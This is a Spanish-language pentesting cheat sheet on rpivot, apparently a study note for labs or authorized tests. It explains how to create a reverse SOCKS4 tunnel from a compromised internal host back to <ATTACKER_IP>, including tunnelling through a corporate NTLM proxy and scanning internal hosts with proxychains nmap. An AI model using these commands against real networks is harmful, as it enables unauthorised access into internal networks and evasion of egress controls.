---
tags:
  - pivoting
  - rpivot
  - socks
---
## Conceptos Clave (TL;DR)

* **Rpivot** es una herramienta en Python que crea un **SOCKS4 reverse**: el cliente corre en el pivote interno y se conecta de vuelta al servidor del atacante, exponiendo la red interna.
* Pensado para escenarios donde el pivote no acepta conexiones entrantes pero sí puede salir hacia el atacante (reverse).
* Soporta pasar a través de un **proxy HTTP corporativo** con autenticación NTLM, útil en redes empresariales.
* Resultado: un SOCKS en el atacante (por defecto 127.0.0.1:1080) para usar con proxychains.

## Herramientas Clave

* **rpivot** (server.py en el atacante, client.py en el pivote — requiere Python 2).
* **proxychains**.

## Metodología Paso a Paso

### Fase 1: Servidor en el atacante
Arrancar `server.py` escuchando el puerto de control y abriendo el SOCKS local.

### Fase 2: Cliente en el pivote
Ejecutar `client.py` apuntando a la IP/puerto del servidor del atacante (reverse).

### Fase 3: Usar el SOCKS
Apuntar proxychains al SOCKS abierto por el servidor.

## Cheat Sheet de Comandos

```bash
# SERVIDOR (atacante): control en 9999, SOCKS en 1080
python2 server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-port 1080

# CLIENTE (pivote): conecta de vuelta al atacante
python2 client.py --server-ip <ATTACKER_IP> --server-port 9999

# CLIENTE a través de proxy HTTP corporativo con NTLM
python2 client.py --server-ip <ATTACKER_IP> --server-port 9999 \
  --ntlm-proxy-ip <PROXY_IP> --ntlm-proxy-port 8080 \
  --domain CORP --username user --password pass

# Atacante: usar el SOCKS
# /etc/proxychains.conf -> socks4 127.0.0.1 1080
proxychains nmap -sT -Pn 10.10.20.50
```

## "Gotchas" y Troubleshooting

* **Reverse**: Como chisel reverse, sirve cuando el pivote no puede recibir conexiones pero sí salir hacia el atacante.
* **Python 2**: rpivot depende de Python 2; en pivotes modernos puede faltar — valorar chisel como alternativa.
* **Proxy NTLM**: Su punto fuerte es atravesar proxies corporativos autenticados, algo que chisel/SSH no hacen de serie.
* **SOCKS4**: Solo SOCKS4 (sin resolución remota de nombres); usar IPs, no hostnames, con proxychains.
